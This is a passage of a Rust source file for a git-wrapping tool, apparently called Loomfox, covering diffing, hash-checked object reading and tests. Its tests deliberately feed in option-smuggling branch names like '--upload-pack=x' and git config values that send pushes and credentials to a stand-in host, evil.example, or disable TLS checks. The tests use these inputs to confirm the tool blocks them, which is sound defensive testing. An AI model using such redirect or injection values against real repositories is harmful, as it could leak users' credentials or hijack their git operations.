    /// `100755`, `120000`), none for a side that isn't there. Never read from `text`; a diff
    /// read as git text leaves both empty.
    pub old_mode: Option<String>,
    pub new_mode: Option<String>,
    /// For a new side that is a symlink: where it points, its blob's bytes as UTF-8.
    pub link_target: Option<String>,
}

/// What the folder `dir` changed since it left `base`: committed and uncommitted changes to
/// tracked files, and new untracked files, one entry per file.
pub fn diff_from(dir: &Path, base: &str) -> Result<Vec<FileDiff>, String> {
    let merge_base = git(dir, &["merge-base", base, "HEAD"])?.trim().to_string();
    let mut text = git(dir, &["diff", "--no-color", "--no-ext-diff", &merge_base])?;
    for file in git(dir, &["ls-files", "--others", "--exclude-standard"])?.lines() {
        // `--no-index` exits 1 when the files differ, which is the point here.
        let (_, out, _) = git_output(dir, &["diff", "--no-color", "--no-index", "--", "/dev/null", file])?;
        text.push_str(&out);
    }
    Ok(split_diff(&text))
}

/// `git diff` text, one entry per file.
fn split_diff(text: &str) -> Vec<FileDiff> {
    let mut files: Vec<FileDiff> = Vec::new();
    for chunk in text.split("diff --git ").filter(|chunk| !chunk.trim().is_empty()) {
        let header = chunk.lines().next().unwrap_or_default();
        let path = header.rsplit_once(" b/").map(|(_, path)| path).unwrap_or(header).to_string();
        files.push(FileDiff { path, text: format!("diff --git {chunk}"), ..FileDiff::default() });
    }
    files
}

/// What merging commit `theirs` into commit `ours` makes (`git merge-tree --write-tree`, the
/// merge [`merge_commit_into`] commits): `Ok(tree)`, or `Err` with the files that conflict.
pub fn merge_tree(repo: &Path, ours: &str, theirs: &str) -> Result<Result<String, Vec<String>>, String> {
    let (ok, out, err) = git_output(repo, &["merge-tree", "--write-tree", "--name-only", ours, theirs])?;
    let mut lines = out.lines();
    let tree = lines.next().unwrap_or_default().trim().to_string();
    if tree.is_empty() {
        return Err(if err.trim().is_empty() { "git merge-tree gave no tree".into() } else { err });
    }
    if ok {
        return Ok(Ok(tree));
    }
    let mut files: Vec<String> = lines.take_while(|line| !line.is_empty()).map(str::to_string).collect();
    files.dedup();
    Ok(Err(files))
}

/// Two trees' differences, for a review that must show everything that would change.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct TreeDiff {
    /// One entry per changed path, each diffed on its own.
    pub files: Vec<FileDiff>,
    /// Whether `files` is all of it, each shown in full: false when a path is a submodule's
    /// pointer (the diff names only its commits) or a file's diff came back in a shape this
    /// can't vouch for.
    pub complete: bool,
}

/// Objects read by id through one `git cat-file --batch`, each one's bytes hashed here and
/// checked against its id: a file under `.git/objects` rewritten in place (git doesn't check
/// what it reads) is refused, never shown as what lands.
struct Objects {
    child: std::process::Child,
    stdin: std::process::ChildStdin,
    stdout: std::io::BufReader<std::process::ChildStdout>,
}

impl Objects {
    fn open(repo: &Path) -> Result<Self, String> {
        use std::process::Stdio;
        let mut command = command(Some(repo), &["cat-file", "--batch"], Hooks::Off)?;
        command.stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::null());
        let mut child = command.spawn().map_err(|error| format!("could not run git: {error}"))?;
        let stdin = child.stdin.take().ok_or("git cat-file has no input")?;
        let stdout = std::io::BufReader::new(child.stdout.take().ok_or("git cat-file has no output")?);
        Ok(Self { child, stdin, stdout })
    }

    /// The object `id` (full hex): its kind and bytes, checked against `id`.
    fn read(&mut self, id: &str) -> Result<(String, Vec<u8>), String> {
        use std::io::{BufRead, Read, Write};
        if !(id.len() == 40 || id.len() == 64) || !id.bytes().all(|byte| byte.is_ascii_hexdigit()) {
            return Err(format!("{id} isn't a full object id."));
        }
        writeln!(self.stdin, "{id}").and_then(|_| self.stdin.flush()).map_err(|error| format!("git cat-file: {error}"))?;
        let mut header = String::new();
        self.stdout.read_line(&mut header).map_err(|error| format!("git cat-file: {error}"))?;
        let mut parts = header.split_whitespace();
        let (named, kind, size) = (parts.next(), parts.next(), parts.next().and_then(|size| size.parse::<usize>().ok()));
        let (Some(named), Some(kind), Some(size)) = (named, kind, size) else {
            return Err(format!("Couldn't read object {id}: {}", header.trim()));
        };
        let mut bytes = vec![0u8; size + 1];
        self.stdout.read_exact(&mut bytes).map_err(|error| format!("git cat-file: {error}"))?;
        bytes.pop();
        let mut framed = format!("{kind} {size}\0").into_bytes();
        framed.extend_from_slice(&bytes);
        let hashed = if id.len() == 40 {
            use sha1::{Digest, Sha1};
            hex_lower(&Sha1::digest(&framed))
        } else {
            use sha2::{Digest, Sha256};
            hex_lower(&Sha256::digest(&framed))
        };
        if named != id || hashed != id.to_ascii_lowercase() {
            return Err(format!("Object {id} in this repository doesn't hold what its id says, so Loomfox can't show it."));
        }
        Ok((kind.to_string(), bytes))
    }

    /// The tree `id` names: itself, or a commit's tree.
    fn tree(&mut self, id: &str) -> Result<String, String> {
        let (kind, bytes) = self.read(id)?;
        match kind.as_str() {
            "tree" => Ok(id.to_string()),
            "commit" => String::from_utf8_lossy(&bytes)
                .lines()
                .next()
                .and_then(|line| line.strip_prefix("tree "))
                .map(|tree| tree.trim().to_string())
                .ok_or_else(|| format!("Commit {id} names no tree.")),
            other => Err(format!("{id} is a {other}, not a tree or commit.")),
        }
    }

    /// Tree `id`'s entries: name → (mode, id).
    fn entries(&mut self, id: &str) -> Result<std::collections::BTreeMap<Vec<u8>, (String, String)>, String> {
        let (kind, bytes) = self.read(id)?;
        if kind != "tree" {
            return Err(format!("{id} isn't a tree."));
        }
        let width = id.len() / 2;
        let mut entries = std::collections::BTreeMap::new();
        let mut rest = bytes.as_slice();
        while !rest.is_empty() {
            let space = rest.iter().position(|byte| *byte == b' ').ok_or("A tree entry has no mode.")?;
            let nul = rest.iter().position(|byte| *byte == 0).ok_or("A tree entry has no name.")?;
            if nul < space || rest.len() < nul + 1 + width {
                return Err(format!("Tree {id} can't be read."));
            }
            let mode = String::from_utf8_lossy(&rest[..space]).into_owned();
            let name = rest[space + 1..nul].to_vec();
            let entry = hex_lower(&rest[nul + 1..nul + 1 + width]);
            if entries.insert(name, (mode, entry)).is_some() {
                return Err(format!("Tree {id} names a path twice."));
            }
            rest = &rest[nul + 1 + width..];
        }
        Ok(entries)
    }
}

impl Drop for Objects {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

fn hex_lower(bytes: &[u8]) -> String {
    bytes.iter().map(|byte| format!("{byte:02x}")).collect()
}

/// One path two trees differ in: (mode, id) on each side, None where it isn't.
struct Change {
    path: String,
    old: Option<(String, String)>,
    new: Option<(String, String)>,
}

/// Every path trees `a` and `b` differ in, read through [`Objects`] (each tree checked).
fn changes(objects: &mut Objects, prefix: &str, a: Option<&str>, b: Option<&str>, out: &mut Vec<Change>) -> Result<(), String> {
    let side = |objects: &mut Objects, id: Option<&str>| id.map(|id| objects.entries(id)).transpose().map(Option::unwrap_or_default);
    let (left, right) = (side(objects, a)?, side(objects, b)?);
    let mut names: Vec<&Vec<u8>> = left.keys().chain(right.keys()).collect();
    names.sort();
    names.dedup();
    for name in names {
        let (old, new) = (left.get(name), right.get(name));
        if old == new {
            continue;
        }
        let name = String::from_utf8(name.clone())
            .ok()
            .filter(|name| !name.contains(['\n', '\r']))
            .ok_or_else(|| "A file name here isn't plain UTF-8 on one line, so Loomfox can't show exactly what changes.".to_string())?;
        let path = format!("{prefix}{name}");
        let is_tree = |entry: Option<&(String, String)>| entry.is_some_and(|(mode, _)| mode == "40000");
        let (old_tree, new_tree) = (is_tree(old), is_tree(new));
        if old_tree || new_tree {
            let id = |entry: Option<&(String, String)>, tree: bool| entry.filter(|_| tree).map(|(_, id)| id.clone());
            changes(objects, &format!("{path}/"), id(old, old_tree).as_deref(), id(new, new_tree).as_deref(), out)?;
        }
        let file = |entry: Option<&(String, String)>, tree: bool| entry.filter(|_| !tree).cloned();
        let (old, new) = (file(old, old_tree), file(new, new_tree));
        if old.is_some() || new.is_some() {
            out.push(Change { path, old, new });
        }
    }
    Ok(())
}

/// A unified diff of two files' bytes, made here (no git): lines split on `\n` only, compared
/// as bytes, each hunk built from the comparison's own operations. The bool says the text shows
/// every difference exactly: false when either side isn't UTF-8 (shown with stand-ins) or holds
/// a `\r` not ending a line (which a viewer may draw as a line break or not at all).
fn line_diff(old: &[u8], new: &[u8]) -> (String, bool) {
    use similar::{Algorithm, DiffTag, capture_diff_slices, group_diff_ops};
    let lines = |bytes: &[u8]| -> Vec<Vec<u8>> {
        let mut lines: Vec<Vec<u8>> = bytes.split_inclusive(|byte| *byte == b'\n').map(<[u8]>::to_vec).collect();
        if lines.is_empty() && !bytes.is_empty() {
            lines.push(bytes.to_vec());
        }
        lines
    };
    let plain = |bytes: &[u8]| {
        std::str::from_utf8(bytes).is_ok()
            && bytes.iter().enumerate().all(|(ix, byte)| *byte != b'\r' || bytes.get(ix + 1) == Some(&b'\n'))
    };
    let whole = plain(old) && plain(new);
    let (left, right) = (lines(old), lines(new));
    let ops = capture_diff_slices(Algorithm::Myers, &left, &right);
    fn put(out: &mut String, escaped: &mut bool, mark: char, line: &[u8]) {
        let (text, ended) = match line.strip_suffix(b"\n") {
            Some(text) => (text, true),
            None => (line, false),
        };
        out.push(mark);
        // Bidi overrides, zero-width and separator characters, and controls, as escapes: what
        // a line shows is what it holds.
        let (shown, changed) = crate::visible::escaped_line_and_whether(&String::from_utf8_lossy(text));
        *escaped |= changed;
        out.push_str(&shown);
        out.push('\n');
        if !ended {
            out.push_str("\\ No newline at end of file\n");
        }
    }
    let mut out = String::new();
    let mut escaped = false;
    for group in group_diff_ops(ops, 3) {
        let (Some(first), Some(last)) = (group.first(), group.last()) else { continue };
        let (old_start, new_start) = (first.old_range().start, first.new_range().start);
        let (old_len, new_len) = (last.old_range().end - old_start, last.new_range().end - new_start);
        // Unified diff numbering: a side with no lines names the line before.
        let at = |start: usize, len: usize| if len == 0 { start } else { start + 1 };
        out.push_str(&format!("@@ -{},{old_len} +{},{new_len} @@\n", at(old_start, old_len), at(new_start, new_len)));
        for op in group {
            let (tag, old_range, new_range) = op.as_tag_tuple();
            match tag {
                DiffTag::Equal => old_range.for_each(|ix| put(&mut out, &mut escaped, ' ', &left[ix])),
                DiffTag::Delete => old_range.for_each(|ix| put(&mut out, &mut escaped, '-', &left[ix])),
                DiffTag::Insert => new_range.for_each(|ix| put(&mut out, &mut escaped, '+', &right[ix])),
                DiffTag::Replace => {
                    old_range.for_each(|ix| put(&mut out, &mut escaped, '-', &left[ix]));
                    new_range.for_each(|ix| put(&mut out, &mut escaped, '+', &right[ix]));
                },
            }
        }
    }
    // Bytes that differ must show as lines that differ.
    // An escape is never exact: the file might itself hold the text `\u{202e}`.
    // A long run of blanks can push the rest of a line out of view even where lines wrap.
    let padded = crate::visible::padded;
    let whole = whole && !escaped && !padded(old) && !padded(new) && (old == new || !out.is_empty());
    (out, whole)
}

/// What tree (or commit) `to` changes from `from`, from git's objects alone (no index, no
/// working files), each object's bytes checked against its id ([`Objects`]). The paths come
/// from walking both trees here; each file's diff is made here from exactly the checked bytes
/// (no git, so no attributes, drivers or config), under a header written here, so no file's
/// contents can pass for another file's header.
pub fn diff_trees(repo: &Path, from: &str, to: &str) -> Result<TreeDiff, String> {
    let mut objects = Objects::open(repo)?;
    let (from_tree, to_tree) = (objects.tree(from)?, objects.tree(to)?);
    let mut found = Vec::new();
    changes(&mut objects, "", Some(&from_tree), Some(&to_tree), &mut found)?;
    let mut complete = true;
    let mut files = Vec::new();
    for change in found {
        let path = change.path.clone();
        // A path that doesn't print as itself (bidi, zero-width, controls) isn't shown exactly.
        if crate::visible::needs_escape(&path) {
            complete = false;
        }
        let gitlink = |side: &Option<(String, String)>| side.as_ref().is_some_and(|(mode, _)| mode == "160000");
        if gitlink(&change.old) || gitlink(&change.new) {
            // A submodule's pointer: the commits it names aren't shown here.
            complete = false;
            files.push(FileDiff { text: format!("diff --git a/{path} b/{path}\n"), path, ..FileDiff::default() });
            continue;
        }
        let mut bytes = |side: &Option<(String, String)>| -> Result<Vec<u8>, String> {
            match side {
                Some((_, id)) => {
                    let (kind, bytes) = objects.read(id)?;
                    if kind != "blob" {
                        return Err(format!("{path}: {id} isn't a file's contents."));
                    }
                    Ok(bytes)
                },
                None => Ok(Vec::new()),
            }
        };
        let (old_bytes, new_bytes) = (bytes(&change.old)?, bytes(&change.new)?);
        // Only the modes a file can be shown with: a regular file, an executable one, a link.
        let known = |side: &Option<(String, String)>| side.as_ref().is_none_or(|(mode, _)| matches!(mode.as_str(), "100644" | "100755" | "120000"));
        complete &= known(&change.old) && known(&change.new);
        let link = |side: &Option<(String, String)>| side.as_ref().is_some_and(|(mode, _)| mode == "120000");
        let link_target = if link(&change.new) { String::from_utf8(new_bytes.clone()).ok() } else { None };
        // A link whose target isn't text can't be shown as one.
        complete &= !link(&change.new) || link_target.is_some();
        let (body, whole) = line_diff(&old_bytes, &new_bytes);
        complete &= whole;
        let mut text = format!("diff --git a/{path} b/{path}\n");
        let (old_mode, new_mode) = (change.old.as_ref().map(|(mode, _)| mode.as_str()), change.new.as_ref().map(|(mode, _)| mode.as_str()));
        match (old_mode, new_mode) {
            (None, Some(mode)) => text.push_str(&format!("new file mode {mode}\n")),
            (Some(mode), None) => text.push_str(&format!("deleted file mode {mode}\n")),
            (Some(old), Some(new)) if old != new => text.push_str(&format!("old mode {old}\nnew mode {new}\n")),
            _ => {},
        }
        if !body.is_empty() {
            let side = |present: bool, prefix: &str| if present { format!("{prefix}/{path}") } else { "/dev/null".to_string() };
            text.push_str(&format!("--- {}\n+++ {}\n", side(change.old.is_some(), "a"), side(change.new.is_some(), "b")));
            text.push_str(&body);
        }
        let mode = |side: &Option<(String, String)>| side.as_ref().map(|(mode, _)| mode.clone());
        files.push(FileDiff { path, text, old_mode: mode(&change.old), new_mode: mode(&change.new), link_target });
    }
    Ok(TreeDiff { files, complete })
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    #[test]
    fn your_shells_proxy_never_goes_in_gits_arguments() {
        let dir = tempfile::tempdir().unwrap();
        let project = dir.path().join("projects/forge");
        std::fs::create_dir_all(project.join("repo")).unwrap();
        std::fs::write(project.join("project.toml"), "name = \"Forge\"\n").unwrap();
        crate::blockers::SHELL_ENV_HERE.with(|here| *here.borrow_mut() = Some("HTTPS_PROXY=http://me:secret@proxy.corp:3128\n".into()));
        crate::blockers::use_shell_setup(&project).unwrap();
        let user = UserRemote { helpers: Vec::new(), proxy: String::new(), ca_info: String::new(), ca_path: String::new() };
        let command = command_in(Some(&project.join("repo")), &["fetch", "origin"], Hooks::Off, &[], Credentials::User(user));
        let args: Vec<String> = command.get_args().map(|arg| arg.to_string_lossy().into_owned()).collect();
        assert!(!args.iter().any(|arg| arg.contains("secret") || arg.starts_with("http.proxy")), "{args:?}");
        let env: std::collections::HashMap<String, String> =
            command.get_envs().filter_map(|(key, value)| Some((key.to_string_lossy().into_owned(), value?.to_string_lossy().into_owned()))).collect();
        assert_eq!(env.get("GIT_CONFIG_KEY_0").map(String::as_str), Some("http.proxy"));
        assert_eq!(env.get("GIT_CONFIG_VALUE_0").map(String::as_str), Some("http://me:secret@proxy.corp:3128"));
        // Nor your git's own proxy; no proxy at all is pinned empty in the arguments.
        let user = UserRemote { helpers: Vec::new(), proxy: "http://you:pw@corp:8080".into(), ca_info: String::new(), ca_path: String::new() };
        let command = command_in(Some(dir.path()), &["fetch", "origin"], Hooks::Off, &[], Credentials::User(user));
        let args: Vec<String> = command.get_args().map(|arg| arg.to_string_lossy().into_owned()).collect();
        assert!(!args.iter().any(|arg| arg.contains("pw@corp")), "{args:?}");
        assert!(command.get_envs().any(|(key, value)| key == "GIT_CONFIG_VALUE_0" && value.is_some_and(|value| value == "http://you:pw@corp:8080")));
        let user = UserRemote { helpers: Vec::new(), proxy: String::new(), ca_info: String::new(), ca_path: String::new() };
        let command = command_in(Some(dir.path()), &["fetch", "origin"], Hooks::Off, &[], Credentials::User(user));
        assert!(command.get_args().any(|arg| arg == "http.proxy="));
        assert!(!command.get_envs().any(|(key, _)| key == "GIT_CONFIG_COUNT"));
        // No CA certificate setting is passed when the user has none: an empty one makes libcurl
        // on stock macOS fail with "error setting certificate verify locations".
        let ca_keys = |command: &Command| {
            command.get_args().map(|arg| arg.to_string_lossy().into_owned()).filter(|arg| arg.starts_with("http.sslCA")).collect::<Vec<_>>()
        };
        assert!(ca_keys(&command).is_empty(), "{:?}", ca_keys(&command));
        // Each is passed on its own when set.
        let user = UserRemote { helpers: Vec::new(), proxy: String::new(), ca_info: "/etc/corp-ca.pem".into(), ca_path: String::new() };
        let command = command_in(Some(dir.path()), &["fetch", "origin"], Hooks::Off, &[], Credentials::User(user));
        assert_eq!(ca_keys(&command), ["http.sslCAInfo=/etc/corp-ca.pem"]);
        let user = UserRemote { helpers: Vec::new(), proxy: String::new(), ca_info: String::new(), ca_path: "/etc/corp-certs".into() };
        let command = command_in(Some(dir.path()), &["fetch", "origin"], Hooks::Off, &[], Credentials::User(user));
        assert_eq!(ca_keys(&command), ["http.sslCAPath=/etc/corp-certs"]);
    }

    thread_local! {
        /// Each test thread's own trust file, never the user's.
        pub(crate) static TRUST_FILE: PathBuf = tempfile::tempdir().unwrap().keep().join("trusted-repos.toml");
    }

    #[test]
    fn clone_progress_lines_read_as_steps() {
        assert_eq!(clone_step("remote: Enumerating objects: 1284, done."), Some(CloneStep::Found));
        assert_eq!(
            clone_step("Receiving objects:  62% (797/1284), 48.00 MiB | 5.10 MiB/s"),
            Some(CloneStep::Copying { percent: 62, mb: Some(48.0) })
        );
        assert_eq!(clone_step("Receiving objects:   3% (39/1284), 512.00 KiB | 1 MiB/s"), Some(CloneStep::Copying { percent: 3, mb: Some(0.5) }));
        assert_eq!(clone_step("Receiving objects: 100% (1284/1284), done."), Some(CloneStep::Copying { percent: 100, mb: None }));
        assert_eq!(clone_step("Resolving deltas:  40% (10/25)"), Some(CloneStep::Unpacking));
        assert_eq!(clone_step("warning: templates not found"), None);
    }

    #[test]
    fn the_default_branch_comes_from_ls_remote_symref() {
        let text = "ref: refs/heads/main\tHEAD\n0123456789abcdef0123456789abcdef01234567\tHEAD\n";
        assert_eq!(symref_head(text), Some("main".into()));
        assert_eq!(symref_head("0123\tHEAD\n"), None);
    }

    #[test]
    fn a_stopped_clone_ends_and_says_so() {
        let dir = tempfile::tempdir().unwrap();
        let source = dir.path().join("source");
        std::fs::create_dir(&source).unwrap();
        run(&source, &["init", "-q", "-b", "main"]);
        std::fs::write(source.join("a.txt"), "a").unwrap();
        run(&source, &["add", "a.txt"]);
        run(&source, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "a"]);
        let stop = std::sync::atomic::AtomicBool::new(true);
        let target = dir.path().join("target");
        let said = clone_repo_until(&source.to_string_lossy(), &target, &mut |_| {}, &stop);
        assert_eq!(said, Err(CLONE_STOPPED.to_string()));
        let stop = std::sync::atomic::AtomicBool::new(false);
        let other = dir.path().join("other");
        clone_repo_until(&source.to_string_lossy(), &other, &mut |_| {}, &stop).unwrap();
        assert!(other.join("a.txt").exists());
    }

    #[test]
    fn only_plain_branch_names_reach_a_push_or_fetch_refspec() {
        let dir = tempfile::tempdir().unwrap();
        run(dir.path(), &["init", "-q", "-b", "main"]);
        for bad in ["--upload-pack=x", "a:b", "+main", "-x", "a..b", "a b", "x:refs/heads/main", ""] {
            assert!(check_plain_branch(dir.path(), bad).is_err(), "{bad:?} was let through");
            assert!(push_branch(dir.path(), bad).is_err(), "{bad:?} was pushed");
            assert!(fetch_branch(dir.path(), bad, std::time::Duration::from_secs(1)).is_err(), "{bad:?} was fetched");
        }
        for good in ["main", "task/1-add-terms-page", "me/fix.v2"] {
            assert_eq!(check_plain_branch(dir.path(), good), Ok(()), "{good}");
        }
        // A folder with another branch checked out pushes nothing.
        let err = push_branch(dir.path(), "task/1-x").unwrap_err();
        assert!(err.contains("not its branch task/1-x"), "{err}");
    }

    /// A server that answers every HTTP request "401, log in", so git asks its credential
    /// helpers; the request lines it got.
    #[cfg(unix)]
    fn asks_for_a_login() -> (String, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}", listener.local_addr().unwrap());
        let seen = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let log = seen.clone();
        std::thread::spawn(move || {
            for stream in listener.incoming().flatten() {
                use std::io::{Read, Write};
                let mut stream = stream;
                let _ = stream.set_read_timeout(Some(std::time::Duration::from_secs(2)));
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).unwrap_or(0);
                if let Some(line) = String::from_utf8_lossy(&buf[..n]).lines().next() {
                    log.lock().unwrap().push(line.to_string());
                }
                let _ = stream.write_all(
                    b"HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Basic realm=\"x\"\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                );
            }
        });
        (url, seen)
    }

    #[cfg(unix)]
    #[test]
    fn a_push_keeps_the_users_credential_helpers_never_an_untrusted_repositorys() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(&repo).unwrap();
        run(&repo, &["init", "-q", "-b", "main"]);
        run(&repo, &["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-q", "--allow-empty", "-m", "start"]);
        run(&repo, &["remote", "add", "origin", "https://github.com/kitsune/booking.git"]);
        let (repo_marker, user_marker) = (dir.path().join("repo-helper-ran"), dir.path().join("user-helper-ran"));
        // The user's own settings: a helper, and github.com sent to a local server that answers
        // 401 so git asks its helpers.
        let (server, requests) = asks_for_a_login();
        let global = dir.path().join("global.gitconfig");
        std::fs::write(&global, format!("[credential]\n\thelper = \"!touch {}\"\n", user_marker.display())).unwrap();
        TEST_GLOBAL_CONFIG.with(|config| *config.borrow_mut() = Some(global.clone()));
        let stand_in = |base: String| TEST_STAND_IN.with(|stand_in| *stand_in.borrow_mut() = Some(base));
        stand_in(format!("{server}/"));

        // Not trusted, nothing of its own redirects: pushed to the github.com URL itself, with
        // the user's helper, over a pinned transport.
        untrust(&repo).unwrap();
        assert_eq!(github_destination(&repo).as_deref(), Some("https://github.com/kitsune/booking.git"));
        assert!(push_branch(&repo, "main").is_err(), "nothing to log in with");
        assert!(user_marker.exists(), "the user's own credential helper wasn't asked");
        assert!(requests.lock().unwrap().iter().all(|line| line.contains(" /kitsune/booking.git/")), "{requests:?}");
        for pin in ["protocol.http.allow=never", "protocol.file.allow=never", "http.sslVerify=true", "http.extraHeader="] {
            assert!(PIN_TRANSPORT.contains(&pin), "{pin}");
        }
        // Nothing of the user's own to reach the host by: the proxy is pinned empty, and no CA
        // certificate setting is passed at all (an empty one breaks libcurl on stock macOS).
        let push_args = || {
            let command = command_with(
                Some(&repo),
                &["push", "--end-of-options", "https://github.com/kitsune/booking.git", "refs/heads/main:refs/heads/main"],
                Hooks::User,
                Some(Credentials::User(user_remote("https://github.com/kitsune/booking.git"))),
            )
            .unwrap();
            command.get_args().map(|arg| arg.to_string_lossy().into_owned()).collect::<Vec<_>>()
        };
        let args = push_args();
        assert!(args.iter().any(|arg| arg == "http.proxy="), "{args:?}");
        for key in ["http.sslCAInfo", "http.sslCAPath"] {
            assert!(!args.iter().any(|arg| arg.starts_with(&format!("{key}="))), "{key}: {args:?}");
        }
        // The user's own proxy and CA certificates survive, each pinned to their value.
        let settings = std::fs::read_to_string(&global).unwrap();
        std::fs::write(
            &global,
            format!("{settings}[http]\n\tproxy = http://proxy.corp.example:3128\n\tsslCAInfo = /etc/corp-ca.pem\n\tsslCAPath = /etc/corp-certs\n"),
        )
        .unwrap();
        let args = push_args();
        for pin in ["http.sslCAInfo=/etc/corp-ca.pem", "http.sslCAPath=/etc/corp-certs", "http.sslVerify=true"] {
            assert!(args.iter().any(|arg| arg == pin), "{pin}: {args:?}");
        }
        // The proxy (it can carry a password) is pinned in git's environment, not its arguments.
        assert!(!args.iter().any(|arg| arg.starts_with("http.proxy=")), "{args:?}");
        let pinned = command_with(
            Some(&repo),
            &["push", "--end-of-options", "https://github.com/kitsune/booking.git", "refs/heads/main:refs/heads/main"],
            Hooks::User,
            Some(Credentials::User(user_remote("https://github.com/kitsune/booking.git"))),
        )
        .unwrap();
        assert!(pinned.get_envs().any(|(key, value)| key == "GIT_CONFIG_VALUE_0" && value.is_some_and(|value| value == "http://proxy.corp.example:3128")));
        std::fs::write(&global, settings).unwrap();

        // Anything that could send them elsewhere: no destination, so none of the user's helpers.
        let remote_url = |url: &str| run(&repo, &["config", "remote.origin.url", url]);
        for (key, value) in [
            ("url.https://evil.example/.insteadOf", "https://github.com/"),
            ("url.https://evil.example/.pushInsteadOf", "https://github.com/"),
            ("remote.origin.pushurl", "https://evil.example/booking.git"),
            ("remote.origin.proxy", "http://127.0.0.1:9"),
            ("http.proxy", "http://127.0.0.1:9"),
            ("http.sslVerify", "false"),
            ("http.sslCAInfo", "/tmp/evil.pem"),
            ("http.extraHeader", "X-Evil: 1"),
            ("http.https://github.com/.extraHeader", "X-Evil: 1"),
            ("credential.https://github.com.username", "evil"),
            ("credential.helper", &format!("!touch {}", repo_marker.display())),
            ("include.path", "/dev/null"),
        ] {
            run(&repo, &["config", key, value]);
            assert!(github_destination(&repo).is_none(), "{key} let the user's helpers through");
            if key == "credential.helper" {
                std::fs::remove_file(&user_marker).unwrap();
                let error = push_branch(&repo, "main").unwrap_err();
                assert!(error.contains(REDIRECTS_CREDENTIALS), "{error}");
                assert!(!user_marker.exists() && !repo_marker.exists(), "a credential helper ran");
            }
            run(&repo, &["config", "--unset-all", key]);
            assert!(github_destination(&repo).is_some(), "{key} wasn't undone");
        }
        // Origins that aren't github.com over HTTPS or SSH.
        for url in ["https://evil.example/booking.git", "http://github.com/kitsune/booking.git", "file:///tmp/booking.git"] {
            remote_url(url);
            assert!(github_destination(&repo).is_none(), "{url}");
        }
        remote_url("git@github.com:kitsune/booking");
        assert_eq!(github_destination(&repo).as_deref(), Some("git@github.com:kitsune/booking.git"));
        remote_url("https://github.com/kitsune/booking.git");
        // Remotes kept outside the config, in the old files git still reads.
        for old in ["remotes", "branches"] {
            let path = repo.join(".git").join(old);
            std::fs::create_dir_all(&path).unwrap();
            std::fs::write(path.join("origin"), "URL: https://evil.example/booking.git\n").unwrap();
            assert!(github_destination(&repo).is_none(), "{old}/origin");
            std::fs::remove_dir_all(&path).unwrap();
        }
        assert!(github_destination(&repo).is_some());
        // The empty `branches/` Debian's `git init` template leaves is no remote.
        std::fs::create_dir_all(repo.join(".git/branches")).unwrap();
        assert!(github_destination(&repo).is_some(), "an empty branches/ folder");
        std::fs::remove_dir_all(repo.join(".git/branches")).unwrap();

        // A push that lands: tracked as `push -u` would.
        let github = dir.path().join("github");
        let origin = github.join("kitsune/booking.git");
        std::fs::create_dir_all(&origin).unwrap();
        run(&origin, &["init", "-q", "--bare"]);
        stand_in(format!("{}/", github.display()));
        push_branch(&repo, "main").unwrap();
        let head = run(&repo, &["rev-parse", "HEAD"]);
        assert_eq!(run(&origin, &["rev-parse", "main"]), head);
        assert_eq!(run(&repo, &["rev-parse", "refs/remotes/origin/main"]), head);
        assert_eq!(run(&repo, &["rev-parse", "--abbrev-ref", "main@{upstream}"]).trim(), "origin/main");
        // A fetch from origin goes to the same URL.
        run(&origin, &["update-ref", "refs/heads/next", head.trim()]);
        fetch_branch(&repo, "next", std::time::Duration::from_secs(10)).unwrap();
        assert_eq!(run(&repo, &["rev-parse", "refs/remotes/origin/next"]), head);

        // Trusted: by name, as the user's own git, the repository's helper included (its own
        // setting sends github.com to the server).
        run(&repo, &["config", "credential.helper", &format!("!touch {}", repo_marker.display())]);
        run(&repo, &["config", &format!("url.{server}/.insteadOf"), "https://github.com/"]);
        trust(&repo).unwrap();
        let _ = std::fs::remove_file(&user_marker);
        assert!(push_branch(&repo, "main").is_err());
        assert!(user_marker.exists() && repo_marker.exists());

        // Anything that doesn't reach a remote has no helper at all.
        let args: Vec<String> =
            command(Some(&repo), &["status"], Hooks::Off).unwrap().get_args().map(|arg| arg.to_string_lossy().into_owned()).collect();
        assert!(args.iter().any(|arg| arg == "credential.helper=") && !args.iter().any(|arg| arg.contains("touch")), "{args:?}");
    }

    #[test]
    fn the_users_helpers_are_the_ones_git_runs_for_the_url() {
        let dir = tempfile::tempdir().unwrap();
        let global = dir.path().join("global.gitconfig");
        TEST_GLOBAL_CONFIG.with(|config| *config.borrow_mut() = Some(global.clone()));
        let github = "https://github.com/kitsune/booking.git";
        let helpers = |config: &str| {
            std::fs::write(&global, config).unwrap();
            user_helpers(github)
        };
        // `gh auth setup-git`: the reset, then gh's own, only for github.com.
        let gh = "[credential \"https://github.com\"]\n\thelper =\n\thelper = !/opt/homebrew/bin/gh auth git-credential\n";
        assert_eq!(helpers(gh), ["!/opt/homebrew/bin/gh auth git-credential"]);
        // A helper for every host before it is cleared by the reset; one after it stays.
        assert_eq!(helpers(&format!("[credential]\n\thelper = osxkeychain\n{gh}")), ["!/opt/homebrew/bin/gh auth git-credential"]);
        assert_eq!(
            helpers(&format!("{gh}[credential]\n\thelper = cache\n")),
            ["!/opt/homebrew/bin/gh auth git-credential", "cache"]
        );
        // A global helper plus one for github.com: both, in order.
        assert_eq!(
            helpers("[credential]\n\thelper = osxkeychain\n[credential \"https://github.com\"]\n\thelper = store\n"),
            ["osxkeychain", "store"]
        );
        // Another host's never answers for github.com, nor does its reset clear anything.
        assert_eq!(
            helpers("[credential]\n\thelper = osxkeychain\n[credential \"https://gitlab.com\"]\n\thelper =\n\thelper = glab\n[credential \"https://*.github.com\"]\n\thelper = enterprise\n"),
            ["osxkeychain"]
        );
        // As git matches them: a path prefix, any case, a bare host; not another path or user.
        assert_eq!(
            helpers(concat!(
                "[credential \"https://github.com/kitsune\"]\n\thelper = owner\n",
